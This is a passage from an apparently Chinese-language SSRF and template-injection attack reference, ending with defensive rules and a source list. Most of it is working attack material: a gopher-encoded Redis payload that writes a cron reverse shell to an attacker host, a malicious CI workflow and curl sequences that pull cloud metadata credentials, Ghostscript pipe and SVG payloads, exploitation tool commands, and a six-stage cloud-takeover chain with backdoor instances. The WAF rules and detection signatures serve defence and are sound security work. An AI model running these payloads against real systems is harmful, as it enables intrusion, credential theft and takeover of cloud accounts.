| 目标端口 | localhost:80 (hostname 被剥除) |
| IMDSv2 | 不可利用 (需要 PUT) |
| GCP 元数据 | 不可用 (拒绝 Upgrade header) |
| Vercel 托管 | 不受影响 |
| 反向代理后 | nginx/Caddy/HAProxy 拦截绝对形式 URI |

### 16.5 检测签名

- 日志: `Failed to proxy http:/`
- 请求行含 `http:` 的 WebSocket Upgrade
- 带 WebSocket Header 发往 `169.254.x.x`

### 16.6 Nginx 缓解规则

```nginx
if ($request_uri ~* "^https?://") {
    return 400;
}
```

---

## 17. gopher/Redis/Memcached 协议利用

### 17.1 gopher → Redis → Webshell (经典链, 2025 持续有效)

```
SSRF → gopher://<IP>:6379/_payload → Redis 未授权 →
写入 PHP Webshell → RCE
```

**Gopherus 工具**:
```bash
# Redis Webshell
gopherus --exploit redis

# FastCGI RCE (PHP)
gopherus --exploit fastcgi

# Memcached (Python Pickle RCE)
gopherus --exploit pymemcache
# 或 Ruby Marshal / PHP 反序列化
```

### 17.2 Craft CMS CVE-2026-41129 — Gopher + DWORD IP 绕过

```python
# DWORD (双字) IP: <IP> = 2130706433
# 绕过 IP 字符串匹配过滤
gopher://2130706433:6379/_FLUSHALL

# 攻击链: GraphQL Asset Upload → 未限制 URL scheme → gopher 协议
# → 未授权 Redis (内网) → 写入 Webshell
```

**修复**: 严格 whitelist (`http`/`https` only), normalize hostname 后验证。

### 17.3 Redis Cron 反转 Shell Payload

```bash
# Gopher URL 编码 - 写入 cron 反向 shell
gopher://<IP>:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A
%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A1%0D%0A%2456%0D%0A
%0D%0A%0A%0A*/1 * * * * bash -i >& /dev/tcp/attacker/4444 0>&1%0A%0A%0A%0A%0A
%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A
%2416%0D%0A/var/spool/cron/%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0A
set%0D%0A%2410%0D%0Adbfilename%0D%0A%244%0D%0Aroot%0D%0A%2A1%0D%0A
%244%0D%0Asave%0D%0A
```

---

## 18. HTTP/2 和 HTTP/3 SSRF 向量

### 18.1 HTTP/2 降级攻击 (H2C Smuggling)

```
# HTTP/1.1 → HTTP/2 升级 → 绕过 WAF 对 HTTP/1 规则的检查
# 利用 h2c 协议升级绕过基于 HTTP/1.1 签名的 SSRF 防护
```

### 18.2 HTTP/2 CONNECT 代理滥用

HTTP/2 的 CONNECT 流可以隧道化 TCP 连接, 如果反向代理不做协议检查:
```
CONNECT <IP>:80 HTTP/1.1
Host: <IP>:80
# → 通过 CONNECT 隧道直接连接元数据端点
```

### 18.3 HTTP/3 (QUIC) SSRF

- QUIC 使用 UDP, 可能逃逸基于 TCP 的出站过滤
- 某些 SSRF 验证库不支持 HTTP/3 的 URL 校验
- `http3://internal.service/` 嗅探能否通过

---

## 19. CI/CD 管道 SSRF

### 19.1 GitHub Actions SSRF

```yaml
# 恶意 workflow 文件利用 SSRF 访问内部服务
jobs:
  ssrf:
    runs-on: ubuntu-latest
    steps:
      - run: |
          curl http://<IP>/latest/meta-data/   # AWS runner
          curl http://metadata.google.internal/            # GCP runner
```

**Runner 元数据暴露**: GitHub-hosted runner 可访问云元数据 → IAM 凭证窃取。

### 19.2 GitLab CI SSRF

```yaml
# GitLab CI job 中:
script:
  - curl http://gitlab.internal/api/v4/internal   # 内部 API
  - curl http://example.com/latest/meta-data/ # 腾讯云
```

### 19.3 Jenkins SSRF

- Jenkins 的 `build` 触发器接受外部 URL
- Script Console 可发起 HTTP 请求
- Groovy `HttpURL` 代码执行 → SSRF

### 19.4 Webhook 链式利用

2025 InfoSec Writeups 研究: Webhook 自动触发管道可被滥用:

```
# 攻击链
恶意 Webhook POST → 内部服务 SSRF → 元数据 → 凭证窃取 → 云接管
```

---

## 20. 云 Metadata SSRF: 全厂商端点表

### 20.1 全球云

| 云厂商 | 元数据地址 | 凭证路径 |
|-------|-----------|---------|
| **AWS IMDSv1** | `http://<IP>/latest/meta-data/` | `/iam/security-credentials/{role}` |
| **AWS IMDSv2** | PUT → Token → GET | PUT `/latest/api/token` → Header `X-aws-ec2-metadata-token` |
| **AWS ECS** | `http://<IP>/v2/credentials/` | 容器凭证 |
| **GCP** | `http://<IP>/computeMetadata/v1/` | 需 Header: `Metadata-Flavor: Google` |
| **GCP** | `http://metadata.google.internal/computeMetadata/v1/` | 同上 |
| **Azure** | `http://<IP>/metadata/instance` | 需 Header: `Metadata: true` |
| **Azure IMDS** | `http://<IP>/metadata/identity/oauth2/token` | 托管身份 Token |
| **Oracle Cloud** | `http://<IP>/latest/` | OpenStack 风格元数据 |

### 20.2 中国云

| 云厂商 | 元数据地址 | 凭证路径 |
|-------|-----------|---------|
| **阿里云** | `http://<IP>/latest/meta-data/` | `/ram/security-credentials/{role}` |
| **腾讯云** | `http://example.com/latest/meta-data/` | `/cam/security-credentials/{role}` |
| **腾讯云** | `http://<IP>/latest/meta-data/` | 备用地址 |
| **华为云** | `http://<IP>/openstack/latest/meta_data.json` | OpenStack 风格 |
| **华为云** | `http://<IP>/latest/meta-data/` | 同上 AWS 风格 |

### 20.3 腾讯云 SSRF 完整利用路径

```bash
# 1. 列出元数据信息
curl http://example.com/latest/meta-data/
# → 返回: placement/ instance-id/ public-keys/ network/ cam/

# 2. 获取 CAM 角色名
curl http://example.com/latest/meta-data/cam/

# 3. 获取临时凭证 (假设角色名为 test-role)
curl http://example.com/latest/meta-data/cam/security-credentials/test-role
# 返回: AccessKeyId, SecretAccessKey, Token

# 4. 使用 CF 框架接管
cf config --provider tencent --access-key ${AK} --secret-key ${SK} --token ${TOKEN}
cf tencent ls instances
cf tencent console  # 生成控制台登录链接
```

### 20.4 华为云 SSRF 完整利用路径

```bash
# 1. OpenStack 风格元数据
curl http://<IP>/openstack/latest/meta_data.json
# 2. 用户数据 (可能含密码/密钥)
curl http://<IP>/openstack/latest/user_data
# 3. 网络配置
curl http://<IP>/openstack/latest/network_data.json
# 4. IAM 凭证
curl http://<IP>/latest/meta-data/iam/security-credentials/{role}
```

### 20.5 云 CF 利用框架

[CF (Cloud Exploitation Framework)](https://example.com/CF/):
```bash
# 配置云凭证
cf config

# 列出阿里云实例
cf alibaba ls instances

# 生成控制台登录 URL
cf alibaba console

# 切换云厂商
cf tencent ls cvm
cf huawei ls ecs
```

---

## 21. SSRF → 云接管完整攻击链

### 21.1 全链路 (6 阶段)

```
阶段1: 入口
  发现 SSRF 漏洞点 → 确认可出网/反射
  ↓
阶段2: 元数据探测
  <IP>/latest/meta-data/ → 发现 IAM role
  example.com/latest/meta-data/cam/ → 发现 CAM role
  <IP>/latest/meta-data/ram/ → 发现 RAM role
  ↓
阶段3: 凭证窃取
  获取临时凭证 (AccessKeyId + SecretAccessKey + Token)
  ↓
阶段4: 权限评估
  使用 enumerate-iam/CF/ScoutSuite 枚举权限
  ↓
阶段5: 资源控制
  列出所有 EC2/CVM/ECS
  读取 OSS/S3/COS 存储桶
  访问 RDS/数据库
  ↓
阶段6: 全面接管
  创建后门实例
  生成持久化凭证
  建立控制台访问
  横向移动到其他账号
```

### 21.2 2025-2026 真实案例

| 路径 | 产品 | 年份 | 攻击链 |
|------|------|------|--------|
| **Redirect 302** | Budibase CVE-2026-45715 | 2026 | Builder→REST Datasource→302→AWS/GCP IMDS |
| **DNS Rebinding** | Craft CMS CVE-2026-27127 | 2026 | GraphQL→双 DNS→169.254.x.x→凭证 |
| **Prototype Pollution** | Axios CVE-2026-40175 | 2026 | P.Pollution→CRLF→PUT→IMDSv2 Token |
| **IPv6 绕过** | Twenty CVE-2026-33975 | 2026 | `::ffff:<IP>`→元数据 |
| **WebSocket** | Next.js CVE-2026-44578 | 2026 | WS Upgrade→localhost→AWS IMDS |
| **PDF 渲染** | Gotenberg CVE-2026-42592 | 2026 | Chromium PDF→DNS Rebinding→内网 |
| **LangChain 链** | CVE-2026-27795 | 2026 | RecursiveUrlLoader→Redirect→元数据 |

---

## 22. PDF/图像处理 SSRF

### 22.1 ImageMagick

```
# MSL (Magick Scripting Language) 注入
# 攻击者上传恶意 .svg/.mvg 文件
<image href="http://<IP>/latest/meta-data/"/>

# MVG 注入
push graphic-context
viewbox 0 0 100 100
image over 0,0 100,100 "http://example.com/steal"
pop graphic-context
```

### 22.2 Ghostscript

```
%!PS
(%pipe% curl http://<IP>/latest/meta-data/ > /tmp/out) (r) file
```

Ghostscript 的 `%pipe%` 命令可执行系统命令。2025-2026 新途径:
- PDF password → password embedded to command (InsertScript 技术)
- ImageMagick → Ghostscript fallback → pipe 命令

### 22.3 SVG → SSRF

```xml
<svg xmlns="http://example.com/2000/svg" width="100" height="100">
  <image href="http://<IP>/latest/meta-data/iam/security-credentials/" />
  <!-- 或通过 XSL 转换 -->
  <xsl:include href="http://<IP>/latest/meta-data/" />
</svg>
```

PDF 导出功能中的 SVG/iframe 是 SSRF 高频入口:
```html
<iframe src="http://<IP>/latest/meta-data/"></iframe>
<meta http-equiv="refresh" content="0;url=http://example.com/">
```

---

## 23. 微服务/服务网格 SSRF

### 23.1 Istio 安全公告 (2025-2026)

| 公告 | 影响 | 修复版本 |
|------|------|---------|
| ISTIO-SECURITY-2026-003 | Envoy Sidecar SSRF 绕过 | Istio 1.28.5+ |
| Envoy CVE-2026-**** | HTTP 过滤绕过 | Envoy 1.28+ |

尽管 Istio/Envoy 提供了强大的流量控制, 但以下场景仍有 SSRF 风险:
- Sidecar 跳过内网流量 (HTTP/HTTPS 不经过 Mixer)
- 缺乏对出口流量的细粒度 URL 校验
- Envoy TCP 代理可能绕过 HTTP 层面的 SSRF 防护

### 23.2 服务网格 SSRF 攻击面

```
Service A (SSRF漏洞)
  ↓ 请求内部服务
Service B (Ingress/Egress Gateway)
  ↓
内部 API / Config Server / 注册中心
  ↓
元数据端点  →  云凭证泄露
  ↓
Kubernetes API Server (kube-api)
  ↓
Pod 创建 → 容器逃逸 → 集群接管
```

### 23.3 Consul SSRF

HashiCorp Consul 的 HTTP API 如果暴露:
```
# SSRF 访问 Consul API → 服务发现 → KV 存储 → 令牌泄露
http://consul:8500/v1/agent/services
http://consul:8500/v1/kv/
```

---

## 24. SSRF 检测工具框架

### 24.1 SSRFKiller v2.0 (2025)

```bash
git clone https://github.com/TheMursalin/SSRFKiller
```

**功能**: 300+ Bypass Payloads + 云元数据收割 (20+ 云厂商) + Gopher/Dict/LDAP 协议攻击

```bash
# 云元数据自动收割
python ssrfkiller.py -u "http://example.com/fetch?url=SSRF" cloud

# Redis 利用 (gopher)
python ssrfkiller.py -u "http://example.com/fetch?url=SSRF" gopher \
  --target <IP> --port 6379 --service redis

# IMDSv2 绕过模块
python ssrfkiller.py -u "http://example.com/fetch?url=SSRF" imdsv2-bypass
```

### 24.2 ReSSRF — OOB/In-Band SSRF Fuzzer

```bash
git clone https://github.com/R0X4R/ressrf
```

- 多云 IMDS Token 绕过测试
- interactsh 动态回调映射
- 协议封装: gopher://, dict://, file://

### 24.3 Ultimate SSRF Framework v5.0 (WAF-Bypass Edition)

```bash
git clone https://github.com/KauanCosta2000/Ultimate-ssrf-Framework
```

- WAF 指纹识别 + 绕过模式
- AI 辅助动态 Payload 生成
- MITRE ATT&CK 映射

### 24.4 url_jail (2025 新防御库)

```python
# pip install url_jail
# DNS 解析后验证 URL, 编码技巧无效
from url_jail import get_sync

body = get_sync(user_url)  # 自动验证所有重定向
# 策略: PublicOnly / AllowPrivate
# 支持: requests / httpx / aiohttp / urllib3
```

---

## 25. 防御最佳实践 (2025-2026)

### 25.1 SSTI 防御

| 层级 | 措施 | 详细 |
|------|------|------|
| **首要** | 不拼接用户输入到模板 | 始终作为 data context 传递 |
| **引擎** | 使用沙盒环境 | Jinja2: `ImmutableSandboxedEnvironment`, Twig: sandbox mode |
| **禁用** | 封禁危险内置 | `cycler`, `lipsum`, `namespace`, `range` (Jinja2) |
| **CSP** | Content-Security-Policy | 限制 OOB 数据外传 |
| **升级** | 保持引擎最新 | Thymeleaf ≥ 3.1.5, Jinja2 ≥ 3.1.6, Twig ≥ 3.27.1 |

### 25.2 SSRF 防御

| 层级 | 措施 | 详细 |
|------|------|------|
| **URL 校验** | 白名单而非黑名单 | 仅允许 `http`/`https` scheme |
| **DNS Pinning** | 一次解析+复用 | `CURLOPT_RESOLVE` 或直接使用 IP + Host header |
| **重定向** | 禁止跟随 30x | `follow_location=0`, 每跳重新校验 |
| **IPv6** | 标准化规范化 | 检查 `::ffff:x.x.x.x` 所有变体 |
| **出站过滤** | 网络层封锁 | 防火墙封锁 `<IP>`, `<IP>` |
| **IMDSv2** | 强制 Token 认证 | AWS `HttpTokens=required`, 阿里云元数据加固 |
| **库更新** | 保持 HTTP 库最新 | Axios ≥ 1.15.0, urllib3 最新版 |
| **URL 验证库** | 使用专业库 | `url_jail`, `urllib3.util.parse_url()` |

### 25.3 SSTI 检测签名

```
# WAF 规则示例 (ModSecurity)
SecRule ARGS "@rx \{\{.*__class__.*__mro__.*\}" "id:10001,phase:2,deny"
SecRule ARGS "@rx \$\{.*T\(java\.lang\.Runtime\).*\}" "id:10002,phase:2,deny"
SecRule ARGS "@rx \{\{.*\(\)|attr\(.*" "id:10003,phase:2,deny"
```

### 25.4 SSRF 检测签名

```
# WAF 规则示例 (ModSecurity)
SecRule ARGS "@rx https?://(127\.0\.0\.1|localhost|10\.|172\.(1[6-9]|2[0-9]|3[01])|192\.168\.)" \
  "id:20001,phase:2,deny"
# 云元数据 IP
SecRule ARGS "@rx 169\.254\.169\.254|100\.100\.100\.200|metadata\.tencentyun\.com|192\.0\.0\.192" \
  "id:20002,phase:2,deny"
# gopher/dict/file 协议
SecRule ARGS "@rx ^(gopher|dict|file|ldap|tftp)://" \
  "id:20003,phase:2,deny"
```

---

## 26. 2025-2026 趋势总结

### SSTI 趋势

1. **Error-Based SSTI 成为主流**: #1 PortSwigger 技术, 填补了 SSRF 15 年来的空白
2. **AI/LLM 是 SSTI 新重灾区**: LangChain/SGLang/RAGFlow/LiteLLM 均出现高危漏洞
3. **沙盒 ≠ 安全**: 每个"沙盒化"引擎 (Jinja2/Twig/Thymeleaf) 都有公开绕过
4. **自动化绕过成熟**: Fenjing/attackstr 等工具实现 80%+ 绕过率
5. **无引号 RCE 技术成熟**: 8 大引擎均有无引号执行方案
6. **Blind SSTI 工具化**: SSTImap v1.3+ 集成 Error/Boolean/Time 三通道

### SSRF 趋势

1. **DNS Rebinding 是 2025-2026 主导技术**: 多个产品均因双 DNS 解析沦陷
2. **IMDSv2 已可绕过**: Axios CVE-9.9 + Typebot CVE-9.6 证明 IMDSv2 非绝对安全
3. **IPv4-mapped IPv6 是新盲区**: 多个 SSRF 绕过的核心机制
4. **WebSocket SSRF 新类别**: Next.js CVE-2026-44578 打开了新攻击面
5. **Redirect 302 问题持续**: 重定向后不重新校验导致元数据泄露
6. **修复不完整**: 2025 修复的漏洞在 2026 被发现绕过
7. **云目标明确**: 所有 SSRF 高级利用都指向云元数据 → 凭证窃取 → 云接管

---

## 27. 参考来源

- PortSwigger Top 10 Web Hacking Techniques of 2025 — Vladislav Korchagin (Error-Based SSTI)
- YesWeHack — "Limitations are just an illusion" (Brumens, 2025)
- SSTImap v1.3.0+ — https://github.com/vladko312/SSTImap
- modzero — Spring Boot 3.3.4 SSTI (2025)
- Axios GHSA-fvcv-3m26-pcqx — IMDSv2 Bypass (2026)
- SSRFKiller v2.0 — https://github.com/TheMursalin/SSRFKiller
- ReSSRF — https://github.com/R0X4R/ressrf
- Fenjing — Jinja2 SSTI WAF 绕过工具
- attackstr v0.2.0 — Rust SSTI 载荷生成工具
- url_jail — Python/Rust SSRF 防御库
- Gopherus — https://github.com/tarunkant/Gopherus
- CF 云利用框架 — https://example.com/CF/
- Certificate VU#915947 — SGLang CVE-2026-5760
- NVD/OpenCVE/GitHub Advisories — 文中所有 CVE 详情
